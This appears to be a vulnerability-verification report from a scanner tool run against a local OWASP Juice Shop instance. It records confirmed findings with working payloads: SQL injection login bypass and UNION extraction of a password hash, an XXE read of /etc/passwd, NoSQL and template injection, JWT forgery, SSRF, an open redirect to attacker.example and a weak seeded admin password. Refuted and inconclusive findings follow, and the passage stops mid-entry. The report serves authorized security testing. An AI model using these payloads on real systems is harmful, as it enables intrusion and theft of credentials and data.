# sinkconfirm — auditable per-candidate verdicts

Run provenance (applies to every verdict below):

```json
{
  "tool": "sinkconfirm",
  "tool_version": "0.1.0",
  "target": "http://localhost:3000",
  "live_runtime": true,
  "offline": false,
  "browser_engines": [
    "chromium",
    "firefox",
    "webkit"
  ],
  "engine_note": "CONFIRMED verdicts are scoped to the engine(s) that observed them; engines absent here are NOT tested, not refuted",
  "oracle": "Playwright headless, dialog+sentinel execution detection",
  "identities": [
    "anonymous",
    "user",
    "admin(authorized seed)"
  ],
  "build_caveats": [
    "Angular CLI Node-version gate lowered 22.22.3 -> 22.22.0 (patch-level only)",
    "VT323 font self-hosted (frontend/src/assets/public/fonts/VT323-Regular.ttf + local @font-face in styles.scss) instead of Google Fonts -- app needs zero network access to fonts.googleapis.com/fonts.gstatic.com; default Angular optimization restored",
    "Cypress binary download skipped (CYPRESS_INSTALL_BINARY=0; test-only dep)"
  ],
  "reset_between_candidates": true,
  "pinned_versions": {
    "sanitize-html": "1.4.2",
    "jwt-decode": "4.0.0"
  }
}
```


## A_6a5b5bdc — **CONFIRMED** (observed)

- from Stage-1 `evidence_kind` = `broken_auth` (readiness `high`)
- sink: `seeded weak password 'admin123'` @ `data/static/users.yml:3`
- strategy: `broken_auth/weak_password`
- notes: Weak seeded admin credential (weakPasswordChallenge class). Server-tier, engine-independent.

**Evidence (each item carries its own strength):**
- `observed` · `weak_credential_login` — the administrator account authenticates with the trivially guessable password 'admin123', yielding a valid admin session.
    - data: `{"status": 200}`

**PoC (reproducible, non-destructive):**
```json
{
  "type": "weak_known_credential",
  "endpoint": "POST /rest/user/login",
  "payload": {
    "email": "admin@juice-sh.op",
    "password": "admin123"
  },
  "observed": {
    "http_status": 200,
    "authenticated_as": "admin@juice-sh.op",
    "token_prefix": "eyJ0eXAiOiJKV1Qi..."
  },
  "non_destructive": "a single login with the seeded credential; nothing is changed"
}
```

## A_a16592ff — **CONFIRMED** (observed)

- from Stage-1 `evidence_kind` = `broken_auth` (readiness `high`)
- sink: `JWT verified with the RSA public key and no algorithm allowlist` @ `lib/insecurity.ts:52`
- strategy: `broken_auth/forged_jwt`
- notes: JWT algorithm-confusion forgery (jwtForgedChallenge class). Server-tier, engine-independent.

**Evidence (each item carries its own strength):**
- `observed` · `forged_signature_accepted` — a token HMAC-signed with the RSA public key was accepted by the server's jwt.verify (no algorithm allowlist), evidenced by jwtForgedChallenge solving. JWT forgery confirmed.
    - data: `{"request_status": 200}`

**PoC (reproducible, non-destructive):**
```json
{
  "type": "forged_jwt_alg_confusion",
  "endpoint": "Authorization: Bearer <forged> on any route",
  "technique": "HS256 token HMAC-signed with the RSA PUBLIC key as the secret (RS256->HS256)",
  "forged_identity": "rsa_lord@juice-sh.op",
  "token_prefix": "eyJhbGciOiJIUzI1NiIsInR5...",
  "observed": {
    "request_status": 200,
    "jwtForgedChallenge_solved": true
  },
  "non_destructive": "presents a forged read-only token; changes nothing"
}
```

## A_fe103a33 — **CONFIRMED** (observed)

- from Stage-1 `evidence_kind` = `broken_auth` (readiness `high`)
- sink: `change-password: current checked only `if (currentPassword)`` @ `routes/changePassword.ts:39`
- strategy: `broken_auth/change_password`
- notes: Change-password lacks a mandatory current-password check (changePasswordBenderChallenge class). Server-tier, engine-independent.

**Evidence (each item carries its own strength):**
- `observed` · `missing_current_password` — change-password succeeded with NO current password supplied, and the new password then authenticated -- the account password was changed without proving knowledge of the old one.
    - data: `{"change_status": 200, "relogin_status": 200}`

**PoC (reproducible, non-destructive):**
```json
{
  "type": "change_password_without_current",
  "endpoint": "GET /rest/user/change-password",
  "payload": {
    "new": "<redacted>",
    "repeat": "<redacted>",
    "current": "(omitted)"
  },
  "observed": {
    "change_status": 200,
    "relogin_with_new_password_status": 200
  },
  "non_destructive": "changes a throwaway account's own password; per-candidate reset wipes it"
}
```

## B_30418413 — **CONFIRMED** (observed)

- from Stage-1 `evidence_kind` = `access_control` (readiness `high`)
- sink: `BasketModel.findOne({where:{id:req.params.id}}) (no owner check)` @ `routes/basket.ts:19`
- strategy: `access_control/idor/basket`
- notes: Broken object-level authorization (basketAccessChallenge class). Server-tier, engine-independent.

**Evidence (each item carries its own strength):**
- `observed` · `cross_user_read` — a brand-new user (bid=None) fetched baskets [1, 2, 3] belonging to other accounts and received their contents; /rest/basket/:id enforces authentication but not ownership. IDOR confirmed.
    - data: `{"accessed": [{"basket_id": 1, "products": 3, "http_status": 200}, {"basket_id": 2, "products": 1, "http_status": 200}, {"basket_id": 3, "products": 1, "http_status": 200}]}`

**PoC (reproducible, non-destructive):**
```json
{
  "type": "idor_broken_object_level_authz",
  "endpoint": "GET /rest/basket/:id",
  "identity": "freshly-registered user (owns no seeded basket)",
  "observed": {
    "own_bid": null,
    "accessed_other_baskets": [
      {
        "basket_id": 1,
        "products": 3,
        "http_status": 200
      },
      {
        "basket_id": 2,
        "products": 1,
        "http_status": 200
      },
      {
        "basket_id": 3,
        "products": 1,
        "http_status": 200
      }
    ]
  },
  "non_destructive": "read-only; fetches other users' baskets by id, changes nothing"
}
```

## R_c3242b6e — **CONFIRMED** (observed)

- from Stage-1 `evidence_kind` = `open_redirect` (readiness `high`)
- sink: `isRedirectAllowed: url.includes(allowedUrl)` @ `lib/insecurity.ts:136`
- strategy: `open_redirect/includes_bypass`
- notes: Unvalidated redirect (redirectChallenge class). Server-tier, engine-independent.

**Evidence (each item carries its own strength):**
- `observed` · `off_site_redirect` — /redirect?to= returned HTTP 302 with Location http://attacker.example/pwn?x=https://blockchain.info/address/1AbKfgvw9psQ41NbLi8kufDQTezwG8DRZm -- an attacker-controlled host, reached by embedding an allowlisted address as a substring. Open redirect confirmed.
    - data: `{"status": 302, "location": "http://attacker.example/pwn?x=https://blockchain.info/address/1AbKfgvw9psQ41NbLi8kufDQTezwG8DRZm"}`

**PoC (reproducible, non-destructive):**
```json
{
  "type": "unvalidated_open_redirect",
  "endpoint": "GET /redirect?to=",
  "payload": "http://attacker.example/pwn?x=https://blockchain.info/address/1AbKfgvw9psQ41NbLi8kufDQTezwG8DRZm",
  "observed": {
    "http_status": 302,
    "location": "http://attacker.example/pwn?x=https://blockchain.info/address/1AbKfgvw9psQ41NbLi8kufDQTezwG8DRZm"
  },
  "technique": "attacker URL carries an allowlisted address as a query-string substring, satisfying the .includes() allowlist",
  "non_destructive": "a single GET observing the 3xx Location header; the redirect is not followed"
}
```

## S_0493220d — **CONFIRMED** (observed)

- from Stage-1 `evidence_kind` = `server_injection` (readiness `high`)
- sink: `reviewsCollection.update({_id:req.body.id}, ..., {multi:true})` @ `routes/updateProductReviews.ts:18`
- strategy: `server_injection/nosqli/reviews`
- notes: NoSQL operator injection in updateProductReviews (noSqlReviewsChallenge class). Server-tier, engine-independent.

**Evidence (each item carries its own strength):**
- `observed` · `nosqli_operator_injection` — a Mongo operator object {'$ne': -1} in req.body.id made the update match and modify 29 reviews in one call (a legitimate scalar id could modify at most 1). NoSQL operator injection confirmed.
    - data: `{"status": 200, "modified": 29}`

**PoC (reproducible, non-destructive):**
```json
{
  "type": "nosql_injection_multi_update",
  "endpoint": "PATCH /rest/products/reviews",
  "payload": {
    "id": {
      "$ne": -1
    },
    "message": "SC-nosql-533b48"
  },
  "observed": {
    "http_status": 200,
    "modified_count": 29
  },
  "non_destructive": "modifies review messages on the authorized throwaway instance; per-candidate reset wipes it immediately after"
}
```

## S_2a2b6d03 — **CONFIRMED** (observed)

- from Stage-1 `evidence_kind` = `server_injection` (readiness `high`)
- sink: `fetch(req.body.imageUrl)` @ `routes/profileImageUrlUpload.ts:24`
- strategy: `server_injection/ssrf`
- notes: SSRF via /profile/image/url (ssrfChallenge class). Server-tier, engine-independent. Proven by reading back the internal endpoint's body from the saved profile image.

**Evidence (each item carries its own strength):**
- `observed` · `ssrf_internal_fetch` — setting imageUrl to the internal http://localhost:3000/rest/admin/application-version made the server fetch it and save the response; reading the saved image back returned that endpoint's body ('{"version": "20.2.0"}'). The server issued an attacker-chosen internal request and its response was exfiltrated. SSRF.
    - data: `{"status": 200}`

**PoC (reproducible, non-destructive):**
```json
{
  "type": "server_side_request_forgery",
  "endpoint": "POST /profile/image/url",
  "payload": {
    "imageUrl": "http://localhost:3000/rest/admin/application-version"
  },
  "observed": {
    "fetched_internal_url": "http://localhost:3000/rest/admin/application-version",
    "exfiltrated_body_via": "GET /assets/public/images/uploads/25.jpg",
    "body_sample": "{\"version\": \"20.2.0\"}",
    "internal_endpoint_returned": "{\"version\": \"20.2.0\"}"
  },
  "non_destructive": "server fetches an internal read-only endpoint; writes one small file in the throwaway instance's uploads dir (wiped on reset)"
}
```

## S_98058794 — **CONFIRMED** (observed)

- from Stage-1 `evidence_kind` = `server_injection` (readiness `high`)
- sink: `eval(username template expr)` @ `routes/userProfile.ts:65`
- strategy: `server_injection/ssti/username`
- notes: SSTI via the pug username template (sstiChallenge class). Arithmetic nonce proves evaluation; the same path reaches eval() for arbitrary expressions. Server-tier, engine-independent.

**Evidence (each item carries its own strength):**
- `observed` · `ssti_eval` — username '#{73*1009}' caused the profile page to render '73657' -- the server evaluated the template expression (73*1009). SSTI -> server-side code execution.
    - data: `{"status": 200, "expr": "#{73*1009}", "rendered": "73657"}`

**PoC (reproducible, non-destructive):**
```json
{
  "type": "server_side_template_injection",
  "endpoint": "POST /profile + GET /profile",
  "payload_username": "#{73*1009}",
  "expected_eval": "73*1009=73657",
  "observed": {
    "http_status": 200,
    "rendered_contains": "73657"
  },
  "non_destructive": "evaluates arithmetic 73*1009; no side effects, only sets own username"
}
```

## S_c2f982eb — **CONFIRMED** (observed)

- from Stage-1 `evidence_kind` = `server_injection` (readiness `high`)
- sink: `sequelize.query(string-built SQL)` @ `routes/search.ts:23`
- strategy: `server_injection/sqli/union`
- notes: UNION-based SQLi in product search (unionSqlInjectionChallenge class). Unique sentinel rules out coincidental data; server-tier, engine-independent.

**Evidence (each item carries its own strength):**
- `observed` · `sqli_union_exfiltration` — a UNION SELECT carrying unique sentinel 'SC-union-7dfccf' appeared verbatim as a product row AND carried a real Users row ({'email': 'J12934@juice-sh.op', 'password_hash': '3c2abc04e4a6ea8f1327d0aae3714b7d'}); attacker-chosen SQL executed and exfiltrated secrets.
    - data: `{"status": 200, "sentinel": "SC-union-7dfccf", "exfil": {"email": "J12934@juice-sh.op", "password_hash": "3c2abc04e4a6ea8f1327d0aae3714b7d"}}`

**PoC (reproducible, non-destructive):**
```json
{
  "type": "union_sql_injection",
  "endpoint": "GET /rest/products/search?q=",
  "payload": "qwert')) UNION SELECT 1, 'SC-union-7dfccf', email || '::' || password, '4','5','6','7','8','9' FROM Users ORDER BY id--",
  "unique_sentinel": "SC-union-7dfccf",
  "observed": {
    "http_status": 200,
    "sentinel_row_returned": true,
    "exfiltrated_first_user": {
      "email": "J12934@juice-sh.op",
      "password_hash": "3c2abc04e4a6ea8f1327d0aae3714b7d"
    }
  },
  "non_destructive": "read-only UNION SELECT; returns rows, alters nothing"
}
```

## S_cbfc8c8d — **CONFIRMED** (observed)

- from Stage-1 `evidence_kind` = `server_injection` (readiness `high`)
- sink: `parseXmlString(uploaded XML)` @ `routes/fileUpload.ts:76`
- strategy: `server_injection/xxe/file_disclosure`
- notes: XXE via /file-upload (xxeFileDisclosureChallenge class). The XML parser runs with XML_PARSE_NOENT|XML_PARSE_DTDLOAD and FS providers. Server-tier, engine-independent.

**Evidence (each item carries its own strength):**
- `observed` · `xxe_external_entity` — an uploaded XML external entity (file:///etc/passwd) resolved server-side and the file contents were echoed back in the upload response (HTTP 410). XXE file disclosure.
    - data: `{"status": 410}`

**PoC (reproducible, non-destructive):**
```json
{
  "type": "xxe_file_disclosure",
  "endpoint": "POST /file-upload (.xml)",
  "payload": "<?xml version=\"1.0\"?>\n<!DOCTYPE foo [ <!ENTITY xxe SYSTEM \"file:///etc/passwd\"> ]>\n<foo>&xxe;</foo>",
  "observed": {
    "http_status": 410,
    "disclosed_file": "/etc/passwd",
    "sample": "root:x:0:0:root:/root:/bin/bashdaemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologinbin:x:2:2:bin:/bin:/usr/sbin/nologinsys:x:3:3:sys:/dev:/usr/sbin/nologinsync:x:4:65534:sync:/bin:/bin/syncgames:x:5:60:games:/usr/games:/usr/sbin/nologinman:x:6:12:man:/var/cache/man:/usr/sbin/nologinlp:x:7:7:lp:/var/spo..."
  },
  "non_destructive": "reads a benign system file (/etc/passwd) via an external entity; no write"
}
```

## S_f6840171 — **CONFIRMED** (observed)

- from Stage-1 `evidence_kind` = `server_injection` (readiness `high`)
- sink: `sequelize.query(string-built SQL)` @ `routes/login.ts:34`
- strategy: `server_injection/sqli/login`
- notes: Boolean SQLi in the login SELECT (loginAdminChallenge class). Server-tier; engine-independent.

**Evidence (each item carries its own strength):**
- `observed` · `sqli_auth_bypass` — login with email="' OR 1=1--" and a wrong password returned HTTP 200 and a valid JWT for admin@juice-sh.op (authentication bypassed via string-built SQL).
    - data: `{"status": 200, "email": "admin@juice-sh.op"}`

**PoC (reproducible, non-destructive):**
```json
{
  "type": "sql_injection_auth_bypass",
  "endpoint": "POST /rest/user/login",
  "payload": {
    "email": "' OR 1=1--",
    "password": "<wrong>"
  },
  "observed": {
    "http_status": 200,
    "authenticated_as": "admin@juice-sh.op",
    "token_prefix": "eyJ0eXAiOiJKV1Qi..."
  },
  "non_destructive": "a read-only SELECT; logs in as the first row without creating/altering data"
}
```

## X_d55e7bc2 — **CONFIRMED** (observed)

- from Stage-1 `evidence_kind` = `discovered_sink` (readiness `medium`)
- sink: `mongo_where: db.ordersCollection.find({ $where: `this.orderId === '${id}'` }).then(` @ `routes/trackOrder.ts:18`
- strategy: `discovered/nosqli/trackorder_where`
- notes: Promoted from a discovered $where sink (noSqlOrdersChallenge class) -- the scanner found it (request value reaches $where via a local), the prover confirmed it live. Engine-independent.

**Evidence (each item carries its own strength):**
- `observed` · `nosqli_where_exfiltration` — an always-true $where injection on track-order returned 3 orders vs 1 for a benign id -- the server evaluated attacker JS in the Mongo $where and exfiltrated all orders. NoSQL injection confirmed.
    - data: `{"benign": 1, "injected": 3}`

**PoC (reproducible, non-destructive):**
```json
{
  "type": "nosql_injection_where_exfiltration",
  "endpoint": "GET /rest/track-order/:id",
  "payload": "' || 'a'=='a",
  "observed": {
    "benign_rows": 1,
    "injected_rows": 3,
    "http_status": 200
  },
  "non_destructive": "read-only $where injection returning existing order rows; nothing modified"
}
```

## C_373efe16 — **REFUTED** (strong_static)

- from Stage-1 `evidence_kind` = `dom_clobbering` (readiness `high`)
- sink: `clobberable-named-reference survey` @ `frontend/src/app:0`
- strategy: `dom_clobbering/no_consumer`
- notes: Positive-evidence coverage result: the delivery sink exists but the consumer does not. Scoped to the current frontend source; re-run the survey if components are added.

**Evidence (each item carries its own strength):**
- `strong_static` · `no_clobbering_gadget` — enumerated the clobberable-consumer surface across the Angular frontend: 19 innerHTML delivery sink(s), 0 consumers of a clobberable named reference. No gadget to clobber -> the class is refuted for this frontend with the enumerated surface as evidence.
    - data: `{"innerhtml_delivery_sinks": 19, "clobberable_consumers": []}`

**Positive refutation evidence:**
```json
{
  "type": "no_clobberable_consumer",
  "innerhtml_delivery_sinks": 19,
  "clobberable_consumers_found": 0,
  "surface_searched": "document.<name>.<prop>, window[name], document.forms, document.getElementsByName, HTMLCollection.namedItem across frontend/src/app (*.ts, *.html; specs excluded)",
  "reason": "DOM clobbering requires app code to READ a named reference an injected id/name attribute could shadow. The frontend has 19 innerHTML delivery sink(s) but ZERO such consumers, so no clobbering gadget exists to drive, independent of delivery."
}
```

## P_01467e6c — **REFUTED** (strong_static)

- from Stage-1 `evidence_kind` = `prototype_pollution` (readiness `medium`)
- sink: `dynamic-key assignment / JSON.parse` @ `routes/recycles.ts:14`
- strategy: `prototype_pollution/refuted`
- notes: Refuted with positive evidence (static non-controllability + observed non-pollution), scoped to this sink. Not a claim about the whole dependency tree.

**Evidence (each item carries its own strength):**
- `strong_static` · `key_not_attacker_controlled` — JSON.parse(req.params.id) is attacker-controlled but its result is used as a scalar id in a DB lookup, never merged into an object graph, so no __proto__ traversal occurs.
- `observed` · `runtime_pollution_probe` — sent __proto__ sentinel payloads to 4 object-consuming endpoint(s); a freshly-constructed object did NOT gain the sentinel property afterward.
    - data: `{"sentinel": "SC-pp-833b50", "endpoints": [{"endpoint": "POST /api/Feedbacks", "status": 500}, {"endpoint": "POST /api/Complaints", "status": 401}, {"endpoint": "POST /rest/basket/1/order", "status": 401}, {"endpoint": "POST /api/Addresss", "status": 401}], "polluted": false, "check": "GET /rest/admin/application-version inspected for an inherited scPolluted property"}`

**Positive refutation evidence:**
```json
{
  "type": "no_attacker_controlled_prototype_path",
  "static": "JSON.parse(req.params.id) is attacker-controlled but its result is used as a scalar id in a DB lookup, never merged into an object graph, so no __proto__ traversal occurs.",
  "runtime_probe": {
    "sentinel": "SC-pp-833b50",
    "endpoints": [
      {
        "endpoint": "POST /api/Feedbacks",
        "status": 500
      },
      {
        "endpoint": "POST /api/Complaints",
        "status": 401
      },
      {
        "endpoint": "POST /rest/basket/1/order",
        "status": 401
      },
      {
        "endpoint": "POST /api/Addresss",
        "status": 401
      }
    ],
    "polluted": false,
    "check": "GET /rest/admin/application-version inspected for an inherited scPolluted property"
  },
  "reason": "the key at this sink is not attacker-controlled into a prototype AND a live __proto__ probe across the object-consuming endpoints produced no observed pollution."
}
```

## P_612e0cad — **REFUTED** (strong_static)

- from Stage-1 `evidence_kind` = `prototype_pollution` (readiness `medium`)
- sink: `dynamic-key assignment / JSON.parse` @ `routes/vulnCodeFixes.ts:40`
- strategy: `prototype_pollution/refuted`
- notes: Refuted with positive evidence (static non-controllability + observed non-pollution), scoped to this sink. Not a claim about the whole dependency tree.

**Evidence (each item carries its own strength):**
- `strong_static` · `key_not_attacker_controlled` — CodeFixes[key] assigns over server-side fix definitions; key does not derive from request input.
- `observed` · `runtime_pollution_probe` — sent __proto__ sentinel payloads to 4 object-consuming endpoint(s); a freshly-constructed object did NOT gain the sentinel property afterward.
    - data: `{"sentinel": "SC-pp-9b55bf", "endpoints": [{"endpoint": "POST /api/Feedbacks", "status": 500}, {"endpoint": "POST /api/Complaints", "status": 401}, {"endpoint": "POST /rest/basket/1/order", "status": 401}, {"endpoint": "POST /api/Addresss", "status": 401}], "polluted": false, "check": "GET /rest/admin/application-version inspected for an inherited scPolluted property"}`

**Positive refutation evidence:**
```json
{
  "type": "no_attacker_controlled_prototype_path",
  "static": "CodeFixes[key] assigns over server-side fix definitions; key does not derive from request input.",
  "runtime_probe": {
    "sentinel": "SC-pp-9b55bf",
    "endpoints": [
      {
        "endpoint": "POST /api/Feedbacks",
        "status": 500
      },
      {
        "endpoint": "POST /api/Complaints",
        "status": 401
      },
      {
        "endpoint": "POST /rest/basket/1/order",
        "status": 401
      },
      {
        "endpoint": "POST /api/Addresss",
        "status": 401
      }
    ],
    "polluted": false,
    "check": "GET /rest/admin/application-version inspected for an inherited scPolluted property"
  },
  "reason": "the key at this sink is not attacker-controlled into a prototype AND a live __proto__ probe across the object-consuming endpoints produced no observed pollution."
}
```

## P_ae6a00f1 — **REFUTED** (strong_static)

- from Stage-1 `evidence_kind` = `prototype_pollution` (readiness `medium`)
- sink: `dynamic-key assignment / JSON.parse` @ `routes/languages.ts:83`
- strategy: `prototype_pollution/refuted`
- notes: Refuted with positive evidence (static non-controllability + observed non-pollution), scoped to this sink. Not a claim about the whole dependency tree.

**Evidence (each item carries its own strength):**
- `strong_static` · `key_not_attacker_controlled` — the iterated key ranges over a server-side i18n JSON file read from disk; an attacker picks WHICH language file (a filename), not the KEYS merged, and the loop compares values, it does not deep-assign attacker keys into a shared object.
- `observed` · `runtime_pollution_probe` — sent __proto__ sentinel payloads to 4 object-consuming endpoint(s); a freshly-constructed object did NOT gain the sentinel property afterward.
    - data: `{"sentinel": "SC-pp-c1b29a", "endpoints": [{"endpoint": "POST /api/Feedbacks", "status": 500}, {"endpoint": "POST /api/Complaints", "status": 401}, {"endpoint": "POST /rest/basket/1/order", "status": 401}, {"endpoint": "POST /api/Addresss", "status": 401}], "polluted": false, "check": "GET /rest/admin/application-version inspected for an inherited scPolluted property"}`

**Positive refutation evidence:**
```json
{
  "type": "no_attacker_controlled_prototype_path",
  "static": "the iterated key ranges over a server-side i18n JSON file read from disk; an attacker picks WHICH language file (a filename), not the KEYS merged, and the loop compares values, it does not deep-assign attacker keys into a shared object.",
  "runtime_probe": {
    "sentinel": "SC-pp-c1b29a",
    "endpoints": [
      {
        "endpoint": "POST /api/Feedbacks",
        "status": 500
      },
      {
        "endpoint": "POST /api/Complaints",
        "status": 401
      },
      {
        "endpoint": "POST /rest/basket/1/order",
        "status": 401
      },
      {
        "endpoint": "POST /api/Addresss",
        "status": 401
      }
    ],
    "polluted": false,
    "check": "GET /rest/admin/application-version inspected for an inherited scPolluted property"
  },
  "reason": "the key at this sink is not attacker-controlled into a prototype AND a live __proto__ probe across the object-consuming endpoints produced no observed pollution."
}
```

## S_45f6bb47 — **REFUTED** (strong_static)

- from Stage-1 `evidence_kind` = `server_injection` (readiness `high`)
- sink: `eval(expression)` @ `routes/captcha.ts:22`
- strategy: `server_injection/code_injection/captcha_not_controlled`
- notes: A dangerous sink (eval) that is nonetheless not exploitable because its argument is server-generated. Refuted with positive evidence, scoped to this call site only.

**Evidence (each item carries its own strength):**
- `strong_static` · `argument_not_attacker_controlled` — expression = firstTerm+operator+secondTerm+operator+thirdTerm, each term Math.floor(Math.random()*..)+1 and each operator from a fixed ['*','+','-'] set; no request field reaches `expression`. The eval argument is provably server-generated.

**Positive refutation evidence:**
```json
{
  "type": "argument_provably_server_generated",
  "source_read": "routes/captcha.ts",
  "reason": "eval(expression) where expression is composed only of server-side Math.random() integer terms and fixed arithmetic operators; no HTTP input reaches it, so no attacker-controlled code can be evaluated."
}
```

## S_0a207493 — **INCONCLUSIVE** (strong_static)

- from Stage-1 `evidence_kind` = `server_injection` (readiness `medium`)
- sink: `parseXmlString(entity expansion)` @ `lib/xml.ts:35`
- strategy: `server_injection/dos/hold`

**Evidence (each item carries its own strength):**
- `strong_static` · `reachable_dos_sink` — parseXmlString(entity expansion) is reachable from POST /file-upload .xml body; the documented exploit is a resource-exhaustion DoS (xxeDosChallenge). Cataloged, not detonated.

**Blocker (why not resolved):** reachable resource-exhaustion DoS at lib/xml.ts:35 (parseXmlString(entity expansion)). Denial-of-service confirmation requires sending a resource-exhaustion payload (a deliberate outage) and is authorized ONLY against an isolated instance the tester owns; it is withheld here. This is NOT a safety conclusion -- the sink is reachable and dangerous.

## S_217cada2 — **INCONCLUSIVE** (strong_static)

- from Stage-1 `evidence_kind` = `server_injection` (readiness `medium`)
- sink: `yaml.load(uploaded YAML)` @ `routes/fileUpload.ts:109`
- strategy: `server_injection/dos/hold`

**Evidence (each item carries its own strength):**
- `strong_static` · `reachable_dos_sink` — yaml.load(uploaded YAML) is reachable from POST /file-upload .yml body; the documented exploit is a resource-exhaustion DoS (yamlBombChallenge). Cataloged, not detonated.

**Blocker (why not resolved):** reachable resource-exhaustion DoS at routes/fileUpload.ts:109 (yaml.load(uploaded YAML)). Denial-of-service confirmation requires sending a resource-exhaustion payload (a deliberate outage) and is authorized ONLY against an isolated instance the tester owns; it is withheld here. This is NOT a safety conclusion -- the sink is reachable and dangerous.

## S_be430f6a — **INCONCLUSIVE** (strong_static)

- from Stage-1 `evidence_kind` = `server_injection` (readiness `medium`)
- sink: `vm.runInContext(safeEval(orderLinesData))` @ `routes/b2bOrder.ts:23`
- strategy: `server_injection/code_injection/vm_dos_hold`

**Evidence (each item carries its own strength):**
- `strong_static` · `reachable_sandbox_eval` — req.body.orderLinesData reaches vm.runInContext('safeEval(orderLinesData)') with a 2s timeout; the timeout itself is the DoS surface (rceChallenge/rceOccupyChallenge).

**Blocker (why not resolved):** reachable user-controlled code runs in a vm.runInContext sandbox; the documented PoC is a deliberate denial-of-service (CPU/ReDoS tie-up or infinite loop). Denial-of-service confirmation requires sending a resource-exhaustion payload (a deliberate outage) and is authorized ONLY against an isolated instance the tester owns; it is withheld here. This is NOT a safety conclusion -- the sink is reachable and dangerous.

## X_02d5c5e4 — **INCONCLUSIVE** (strong_static)

- from Stage-1 `evidence_kind` = `discovered_sink` (readiness `medium`)
- sink: `yaml_load: const codingChallengeInfos = yaml.load(fs.readFileSync('./data/static/` @ `routes/vulnCodeFixes.ts:81`
- strategy: `discovered/dos`

**Evidence (each item carries its own strength):**
- `strong_static` · `signature_match` — static signature 'yaml_load' matched dos sink shape at routes/vulnCodeFixes.ts:81.
    - data: `{"signature": "yaml_load", "family": "dos", "triage": null}`

**Blocker (why not resolved):** discovered dos sink shape at routes/vulnCodeFixes.ts:81 (signature 'yaml_load'): yaml_load: const codingChallengeInfos = yaml.load(fs.readFileSync('./data/static/. No automated prover for this specific call site yet, so it is NOT confirmed and NOT dismissed as safe.

## X_0b643f21 — **INCONCLUSIVE** (strong_static)

- from Stage-1 `evidence_kind` = `discovered_sink` (readiness `medium`)
- sink: `mongo_query_with_req: const card = await CardModel.findOne({ where: { id: req.params.id, Use` @ `routes/payment.ts:41`
- strategy: `discovered/nosqli`

**Evidence (each item carries its own strength):**
- `strong_static` · `signature_match` — static signature 'mongo_query_with_req' matched nosqli sink shape at routes/payment.ts:41 (triage: owner_scoped).
    - data: `{"signature": "mongo_query_with_req", "family": "nosqli", "triage": "owner_scoped"}`

**Blocker (why not resolved):** discovered nosqli sink shape at routes/payment.ts:41 (signature 'mongo_query_with_req'): mongo_query_with_req: const card = await CardModel.findOne({ where: { id: req.params.id, Use. The selector also keys on the caller's identity (UserId/SessionId), so this is likely a legitimate owner-scoped lookup -- LOW signal, but object-level authorization is not proven, so it is held, not dismissed. No automated prover for this specific call site yet, so it is NOT confirmed and NOT dismissed as safe.

## X_233340fb — **INCONCLUSIVE** (strong_static)

- from Stage-1 `evidence_kind` = `discovered_sink` (readiness `medium`)
- sink: `mongo_query_with_req: const item = await BasketItemModel.findOne({ where: { id: req.params.i` @ `routes/basketItems.ts:68`
- strategy: `discovered/nosqli`

**Evidence (each item carries its own strength):**
- `strong_static` · `signature_match` — static signature 'mongo_query_with_req' matched nosqli sink shape at routes/basketItems.ts:68 (triage: request_selector).
    - data: `{"signature": "mongo_query_with_req", "family": "nosqli", "triage": "request_selector"}`

**Blocker (why not resolved):** discovered nosqli sink shape at routes/basketItems.ts:68 (signature 'mongo_query_with_req'): mongo_query_with_req: const item = await BasketItemModel.findOne({ where: { id: req.params.i. The selector is request-derived with no visible ownership key -- HIGHER signal; a prover should drive it with an operator/object payload. No automated prover for this specific call site yet, so it is NOT confirmed and NOT dismissed as safe.

## X_26afaefa — **INCONCLUSIVE** (strong_static)

- from Stage-1 `evidence_kind` = `discovered_sink` (readiness `medium`)
- sink: `xml_entity_parse: export async function parseXmlString (data: string, timeoutMs = 2000):` @ `lib/xml.ts:33`
- strategy: `discovered/xxe`

**Evidence (each item carries its own strength):**
- `strong_static` · `signature_match` — static signature 'xml_entity_parse' matched xxe sink shape at lib/xml.ts:33.
    - data: `{"signature": "xml_entity_parse", "family": "xxe", "triage": null}`

**Blocker (why not resolved):** discovered xxe sink shape at lib/xml.ts:33 (signature 'xml_entity_parse'): xml_entity_parse: export async function parseXmlString (data: string, timeoutMs = 2000):. No automated prover for this specific call site yet, so it is NOT confirmed and NOT dismissed as safe.

## X_2ac737de — **INCONCLUSIVE** (strong_static)

- from Stage-1 `evidence_kind` = `discovered_sink` (readiness `medium`)
- sink: `mongo_query_with_req: const card = cardId ? await CardModel.findOne({ where: { id: cardId, U` @ `routes/wallet.ts:24`
- strategy: `discovered/nosqli`

**Evidence (each item carries its own strength):**
- `strong_static` · `signature_match` — static signature 'mongo_query_with_req' matched nosqli sink shape at routes/wallet.ts:24 (triage: owner_scoped).
    - data: `{"signature": "mongo_query_with_req", "family": "nosqli", "triage": "owner_scoped"}`

**Blocker (why not resolved):** discovered nosqli sink shape at routes/wallet.ts:24 (signature 'mongo_query_with_req'): mongo_query_with_req: const card = cardId ? await CardModel.findOne({ where: { id: cardId, U. The selector also keys on the caller's identity (UserId/SessionId), so this is likely a legitimate owner-scoped lookup -- LOW signal, but object-level authorization is not proven, so it is held, not dismissed. No automated prover for this specific call site yet, so it is NOT confirmed and NOT dismissed as safe.

## X_2acd0945 — **INCONCLUSIVE** (strong_static)

- from Stage-1 `evidence_kind` = `discovered_sink` (readiness `medium`)
- sink: `mongo_query_with_req: const captcha = await CaptchaModel.findOne({ where: { captchaId: req.b` @ `routes/captcha.ts:37`
- strategy: `discovered/nosqli`

**Evidence (each item carries its own strength):**
- `strong_static` · `signature_match` — static signature 'mongo_query_with_req' matched nosqli sink shape at routes/captcha.ts:37 (triage: request_selector).
    - data: `{"signature": "mongo_query_with_req", "family": "nosqli", "triage": "request_selector"}`

**Blocker (why not resolved):** discovered nosqli sink shape at routes/captcha.ts:37 (signature 'mongo_query_with_req'): mongo_query_with_req: const captcha = await CaptchaModel.findOne({ where: { captchaId: req.b. The selector is request-derived with no visible ownership key -- HIGHER signal; a prover should drive it with an operator/object payload. No automated prover for this specific call site yet, so it is NOT confirmed and NOT dismissed as safe.

## X_2ea70715 — **INCONCLUSIVE** (strong_static)

- from Stage-1 `evidence_kind` = `discovered_sink` (readiness `medium`)
- sink: `mongo_query_with_req: const deliveryMethodFromModel = await DeliveryModel.findOne({ where: {` @ `routes/order.ts:125`
- strategy: `discovered/nosqli`

**Evidence (each item carries its own strength):**
- `strong_static` · `signature_match` — static signature 'mongo_query_with_req' matched nosqli sink shape at routes/order.ts:125 (triage: request_selector).
    - data: `{"signature": "mongo_query_with_req", "family": "nosqli", "triage": "request_selector"}`

